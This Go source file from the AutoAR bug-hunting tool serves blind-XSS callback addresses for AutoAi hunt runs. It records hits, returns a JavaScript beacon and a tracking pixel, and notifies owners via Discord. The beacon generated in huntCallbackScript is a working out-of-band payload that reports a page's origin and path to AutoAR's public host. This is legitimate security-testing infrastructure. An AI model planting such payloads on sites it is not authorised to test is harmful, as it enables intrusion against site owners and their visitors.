package api

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"net/netip"
	"net/url"
	"os"
	"slices"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
	"unicode"

	"github.com/gin-gonic/gin"
	"github.com/h0tak88r/AutoAR/internal/db"
	"github.com/h0tak88r/AutoAR/internal/huntengine"
	"github.com/h0tak88r/AutoAR/internal/utils"
)

// Callback addresses for hunts: /c/<id> for plain requests and /c/<id>.js for a
// script tag. The engine asks for them with its token; the addresses themselves
// are open to the internet, and all that arrives there is untrusted.

const (
	huntHitPrefix  = "/c/"
	huntHitWait    = 5 * time.Second // for a slow body
	huntHitBody    = 1000
	huntHitValue   = 300 // one header, a path, a page
	huntHitNames   = 20  // headers named without their value
	huntNoteMax    = 300
	huntHitsShown  = 50 // addresses on the page
	huntCallbackNS = 3 * time.Second

	// huntCallbackPatience is how long a running hunt has to read a hit itself
	// before the owner is told.
	huntCallbackPatience = 5 * time.Minute
	// huntCallbackQuiet is the time between two messages about one hunt.
	huntCallbackQuiet = time.Hour

	publicOriginKey = "public_origin"
	publicURLEnv    = "AUTOAR_PUBLIC_URL"
)

var (
	// huntHitHeaders are kept with their value. Of all others only the name is:
	// they can hold a credential.
	huntHitHeaders = []string{"Accept", "Content-Type", "Origin", "Referer", "Via", "X-Forwarded-For"}
	// huntHitPlain say nothing about the sender, or come from the proxy in front.
	huntHitPlain = []string{"User-Agent", "Accept-Encoding", "Connection", "Content-Length", "X-Forwarded-Host",
		"X-Forwarded-Port", "X-Forwarded-Proto", "X-Forwarded-Server", "X-Real-Ip", huntengine.OwnHitHeader}
)

func registerHuntCallbackRoutes(r *gin.Engine) {
	g := r.Group(huntengine.CallbacksPath, huntEngineTokenOnly)
	g.POST("", huntCreateCallback)
	g.GET("", huntUnreadCallbacks)
	g.GET("/:id", huntReadCallback)
}

// ── For the engine ───────────────────────────────────────────────────────────

func huntCreateCallback(c *gin.Context) {
	var in struct {
		Owner string `json:"owner"`
		Note  string `json:"note"`
	}
	c.Request.Body = http.MaxBytesReader(c.Writer, c.Request.Body, 1<<16)
	if err := c.ShouldBindJSON(&in); err != nil || in.Owner == "" || len(in.Owner) > 200 {
		c.JSON(http.StatusBadRequest, gin.H{"error": "The request is not valid."})
		return
	}
	base, own, why := huntCallbackBase(c.Request.Context())
	if why != "" {
		c.JSON(http.StatusConflict, gin.H{"error": why})
		return
	}
	if ip := callbackSource(c); !slices.Contains(own, ip) {
		own = append(own, ip)
	}
	cb, err := db.CreateHuntCallback(in.Owner, clipRunes(redactHuntText(hitText(in.Note)), huntNoteMax), own, time.Now())
	if errors.Is(err, db.ErrHuntCallbacksFull) {
		c.JSON(http.StatusConflict, gin.H{"error": "this hunt has used up its callback addresses."})
		return
	}
	if err != nil {
		log.Printf("[hunt-callback] create: %v", err)
		c.JSON(http.StatusInternalServerError, gin.H{"error": "AutoAR could not save the address."})
		return
	}
	c.JSON(http.StatusCreated, huntCallbackView(cb, base))
}

func huntReadCallback(c *gin.Context) {
	cb, ok, err := db.ReadHuntCallback(c.Param("id"), c.Query("owner"))
	if err != nil {
		log.Printf("[hunt-callback] read: %v", err)
		c.JSON(http.StatusInternalServerError, gin.H{"error": "AutoAR could not read the address."})
		return
	}
	if !ok {
		c.JSON(http.StatusNotFound, gin.H{"error": "there is no such address of this hunt or chat."})
		return
	}
	c.JSON(http.StatusOK, huntCallbackView(cb, publicOrigin()))
}

// huntUnreadCallbacks is what the engine asks for while a hunt runs: a late hit is
// news for it.
func huntUnreadCallbacks(c *gin.Context) {
	list, err := db.UnreadHuntCallbacks(c.Query("owner"))
	if err != nil {
		log.Printf("[hunt-callback] new hits: %v", err)
		c.JSON(http.StatusInternalServerError, gin.H{"error": "AutoAR could not read the addresses."})
		return
	}
	out, base := make([]gin.H, 0, len(list)), publicOrigin()
	for _, cb := range list {
		out = append(out, huntCallbackView(cb, base))
	}
	c.JSON(http.StatusOK, gin.H{"callbacks": out})
}

func huntCallbackView(cb db.HuntCallback, base string) gin.H {
	u := base + huntHitPrefix + cb.ID
	return gin.H{"id": cb.ID, "note": cb.Note, "url": u, "script": u + ".js", "created_at": cb.CreatedAt,
		"expires_at": cb.ExpiresAt, "more": cb.More, "hits": cb.Hits}
}

// publicOrigin is where AutoAR is reached from outside: AUTOAR_PUBLIC_URL, or
// the address an admin last opened it at. The engine only knows the internal one.
func publicOrigin() string {
	if v := strings.TrimRight(strings.TrimSpace(os.Getenv(publicURLEnv)), "/"); v != "" {
		return v
	}
	v, _ := db.GetSetting(publicOriginKey)
	return v
}

var publicOriginSeen sync.Map // origins looked at since the start

// notePublicOrigin remembers the address an admin opens AutoAR at when it is a
// public one. Without a login anybody could name one, so nothing is learned then.
// The page of the hunts asks again and again, so a name that did not resolve gets
// its next chance.
func notePublicOrigin(c *gin.Context) {
	base := mcpBaseURL(c)
	if os.Getenv(publicURLEnv) != "" || !requestIsAdmin(c) || currentUsername(c) == "" {
		return
	}
	if _, seen := publicOriginSeen.LoadOrStore(base, true); seen {
		return
	}
	go func() {
		defer utils.RecoverPanic("public-origin")
		if _, why := publicAddrs(context.Background(), base); why != "" {
			publicOriginSeen.Delete(base)
			return
		}
		if err := db.SetSetting(publicOriginKey, base); err != nil {
			log.Printf("[hunt-callback] public address: %v", err)
		}
	}()
}

// huntCallbackBase is the origin for callback addresses and the addresses it
// stands for, or why targets cannot reach AutoAR.
func huntCallbackBase(ctx context.Context) (base string, addrs []string, why string) {
	if base = publicOrigin(); base == "" {
		return "", nil, "AutoAR does not know its public address; an admin sets it in Settings, AutoAi."
	}
	addrs, why = publicAddrs(ctx, base)
	return base, addrs, why
}

func publicAddrs(ctx context.Context, base string) (addrs []string, why string) {
	u, err := url.Parse(base)
	if err != nil || u.Scheme != "http" && u.Scheme != "https" || u.Hostname() == "" {
		return nil, "AutoAR's public address, " + base + ", is not a web address."
	}
	ctx, cancel := context.WithTimeout(ctx, huntCallbackNS)
	defer cancel()
	list, err := net.DefaultResolver.LookupNetIP(ctx, "ip", u.Hostname())
	if err != nil || len(list) == 0 {
		return nil, "AutoAR's public name " + u.Hostname() + " does not resolve."
	}
	for _, a := range list {
		a = a.Unmap()
		if !pocdayPublicIP(a.AsSlice()) {
			return nil, "AutoAR's address " + u.Host + " cannot be reached from the internet."
		}
		addrs = append(addrs, a.String())
	}
	return addrs, ""
}

// ── Open to the internet ─────────────────────────────────────────────────────

// serveHuntCallback answers requests to a callback address, whatever the method.
// It comes before the access log, which a flood would fill, and hands everything
// it does not know on, so that an unknown id gets the same 404 as any other path.
func serveHuntCallback(c *gin.Context) {
	rest, ok := strings.CutPrefix(c.Request.URL.Path, huntHitPrefix)
	if !ok || len(rest) < db.HuntCallbackIDLen {
		return
	}
	id, suffix := strings.ToLower(rest[:db.HuntCallbackIDLen]), rest[db.HuntCallbackIDLen:]
	if strings.Trim(id, "abcdefghijklmnopqrstuvwxyz234567") != "" {
		return
	}
	now := time.Now()
	cb, found, err := db.GetHuntCallback(id)
	if err != nil || !found || now.Unix() >= cb.ExpiresAt {
		return
	}
	c.Abort()
	h := newHuntHit(c, suffix, now)
	h.Own = huntengine.IsOwnHit(id, c.GetHeader(huntengine.OwnHitHeader))
	if err := db.AddHuntCallbackHit(cb, h); err != nil {
		huntHitLog.Do(func() { log.Printf("[hunt-callback] a hit was not saved: %v", err) })
	}
	head := c.Writer.Header()
	head.Set("Cache-Control", "no-store")
	head.Set("Access-Control-Allow-Origin", "*")
	head.Set("Cross-Origin-Resource-Policy", "cross-origin")
	switch h.Kind {
	case db.HuntHitScript:
		c.Data(http.StatusOK, "application/javascript; charset=utf-8", huntCallbackScript(firstNonEmptyStr(publicOrigin(), mcpBaseURL(c)), id))
	case db.HuntHitPage:
		c.Data(http.StatusOK, "image/gif", huntHitPixel)
	default:
		c.Data(http.StatusOK, "text/plain; charset=utf-8", nil)
	}
}

var (
	huntHitLog   sync.Once // the endpoint is open: one line, not one per request
	huntHitPixel = []byte("GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;")
)

// huntCallbackScript tells the page it runs on, by origin and path, and nothing
// else of it.
func huntCallbackScript(base, id string) []byte {
	u, _ := json.Marshal(base + huntHitPrefix + id + ".gif?o=")
	return []byte(`(function(){try{var u=` + string(u) + `+encodeURIComponent(self.origin)+"&p="+encodeURIComponent(location.pathname),` +
		`i=new Image();i.referrerPolicy="no-referrer";i.onerror=function(){fetch(u,{mode:"no-cors",credentials:"omit",referrerPolicy:"no-referrer"})};i.src=u}catch(e){}})();`)
}

func newHuntHit(c *gin.Context, suffix string, now time.Time) db.HuntCallbackHit {
	r := c.Request
	h := db.HuntCallbackHit{At: now.Unix(), Kind: db.HuntHitRequest, Source: callbackSource(c),
		Method: clipRunes(hitText(r.Method), 20), UserAgent: clipRunes(hitText(r.UserAgent()), huntHitValue)}
	if suffix == ".js" {
		h.Kind = db.HuntHitScript
	}
	if page := pageOnly(r.URL.Query().Get("o") + r.URL.Query().Get("p")); suffix == ".gif" && page != "" {
		h.Kind, h.Page = db.HuntHitPage, page
		return h
	}
	h.Path = clipRunes(hitText(r.RequestURI), huntHitValue)
	var names []string
	for name, values := range r.Header {
		value := strings.Join(values, ", ")
		if name == "Referer" {
			value = pageOnly(value)
		}
		switch {
		case slices.Contains(huntHitPlain, name) || name == "X-Forwarded-For" && value == h.Source:
		case slices.Contains(huntHitHeaders, name):
			h.Headers = append(h.Headers, name+": "+clipRunes(hitText(value), huntHitValue))
		default:
			names = append(names, clipRunes(hitText(name), 60))
		}
	}
	sort.Strings(h.Headers)
	sort.Strings(names)
	if len(names) > 0 {
		h.Headers = append(h.Headers, "also sent: "+strings.Join(names[:min(len(names), huntHitNames)], ", "))
	}
	if r.ContentLength != 0 {
		_ = http.NewResponseController(c.Writer).SetReadDeadline(now.Add(huntHitWait))
		body, _ := io.ReadAll(io.LimitReader(r.Body, huntHitBody))
		h.Body = hitBody(string(body))
	}
	return h
}

// pageOnly is the address of a page without its query and fragment, which can
// hold a token.
func pageOnly(raw string) string {
	raw, _, _ = strings.Cut(raw, "?")
	raw, _, _ = strings.Cut(raw, "#")
	return clipRunes(hitText(raw), huntHitValue)
}

// hitText is s without what does not belong into a text. Agents read hits as lines,
// so a value with a line break of its own would pass for another hit.
func hitText(s string) string {
	return strings.TrimSpace(strings.Map(func(r rune) rune {
		if !unicode.IsPrint(r) {
			return -1
		}
		return r
	}, strings.ToValidUTF8(s, "")))
}

// hitBody keeps the lines of a body.
func hitBody(s string) string {
	lines := strings.Split(s, "\n")
	for i, line := range lines {
		lines[i] = hitText(strings.ReplaceAll(line, "\t", " "))
	}
	return strings.TrimSpace(strings.Join(lines, "\n"))
}

// callbackSource is the address a request came from. When AutoAR is not told to
// trust the proxy in front of it, it sees that proxy's private address, and the
// proxy has written the sender's last.
func callbackSource(c *gin.Context) string {
	ip := c.ClientIP()
	if a, err := netip.ParseAddr(ip); err == nil && (a.IsPrivate() || a.IsLoopback()) {
		chain := strings.Split(strings.Join(c.Request.Header.Values("X-Forwarded-For"), ","), ",")
		if b, err := netip.ParseAddr(strings.TrimSpace(chain[len(chain)-1])); err == nil {
			return b.Unmap().String()
		}
	}
	return ip
}

// ── For the owner ────────────────────────────────────────────────────────────

// huntCallbackOwner names the hunt or chat of an address and links to its page.
func huntCallbackOwner(owner string) (name, link string) {
	kind, id, _ := strings.Cut(owner, ":")
	id, _, _ = strings.Cut(id, "@")
	if kind != "task" {
		id = strings.TrimPrefix(id, "conv-")
		return "Chat " + id, huntPagePrefix + "/chat/?c=" + url.QueryEscape(id)
	}
	name = "AutoAi run " + id
	if n, err := strconv.ParseInt(id, 10, 64); err == nil {
		if t, ok, err := db.GetHuntEngineTask(n); err == nil && ok {
			name += " (" + t.Handle + ")"
		}
	}
	return name, huntPagePrefix + huntTaskPath(id)
}

func apiListHuntCallbacks(c *gin.Context) {
	list, waiting, err := db.HitHuntCallbacks(huntHitsShown, time.Now())
	if err != nil {
		c.JSON(http.StatusInternalServerError, gin.H{"error": err.Error()})
		return
	}
	out := make([]gin.H, 0, len(list))
	for _, cb := range list {
		name, link := huntCallbackOwner(cb.Owner)
		out = append(out, gin.H{"id": cb.ID, "hunt": name, "link": link, "note": cb.Note, "created_at": cb.CreatedAt,
			"expires_at": cb.ExpiresAt, "last_hit": cb.LastHit, "more": cb.More, "hits": cb.Hits})
	}
	c.JSON(http.StatusOK, gin.H{"callbacks": out, "waiting": waiting})
}

// huntCallbackChannel is where Blind XSS fires go. Tests replace it.
var huntCallbackChannel = func(msg string) { utils.QueueDiscordText("hunts_callbacks", msg) }

var huntCallbackTold = map[string]time.Time{} // owner -> last message; one goroutine

// tellHuntCallbacks sends one message about each hunt whose addresses were hit
// without the hunt reading it: most often it is over. However many hits come in,
// an address is told about once, and a hunt at most once an hour.
func tellHuntCallbacks(now time.Time) error {
	list, err := db.UntoldHuntCallbacks(now.Add(-huntCallbackPatience))
	if err != nil {
		return err
	}
	byOwner := map[string][]db.HuntCallback{}
	for _, cb := range list {
		byOwner[cb.Owner] = append(byOwner[cb.Owner], cb)
	}
	for owner, cbs := range byOwner {
		if last, ok := huntCallbackTold[owner]; ok && now.Sub(last) < huntCallbackQuiet {
			continue
		}
		if err := db.ToldHuntCallbacks(cbs); err != nil {
			return err // or the same message goes out again and again
		}
		huntCallbackTold[owner] = now
		sendHuntCallback(owner, cbs)
	}
	return nil
}

func sendHuntCallback(owner string, cbs []db.HuntCallback) {
	// A script that ran says more than any other hit.
	i := max(0, slices.IndexFunc(cbs, func(cb db.HuntCallback) bool { return cb.Hits[0].Kind == db.HuntHitPage }))
	h, note := cbs[i].Hits[0], cbs[i].Note
	name, _ := huntCallbackOwner(owner)
	quote := func(s string) string { return "`" + strings.ReplaceAll(clipRunes(s, 200), "`", "'") + "`" }
	what := h.Method + " request"
	switch h.Kind {
	case db.HuntHitScript:
		what = "The script was loaded"
	case db.HuntHitPage:
		what = "The script ran on " + quote(h.Page)
	}
	body := fmt.Sprintf("%s: %s from %s", name, what, quote(h.Source))
	if h.UserAgent != "" {
		body += ", " + quote(h.UserAgent)
	}
	if note != "" {
		body += "\nPlaced for: " + quote(note)
	}
	if n := len(cbs) - 1; n > 0 {
		body += fmt.Sprintf("\nOther addresses of this AutoAi run that were hit: %d", n)
	}
	n := db.Notification{Kind: "hunt_callback", Title: "An AutoAi run's callback address was hit", Body: strings.ReplaceAll(body, "`", ""), Link: "/blind-xss"}
	if err := db.CreateNotification(n); err != nil {
		log.Printf("[hunt-callback] notification failed: %v", err)
	}
	msg := "**" + n.Title + "**\n" + body
	if base := publicOrigin(); base != "" {
		msg += "\n" + base + n.Link
	}
	huntCallbackChannel(msg)
}
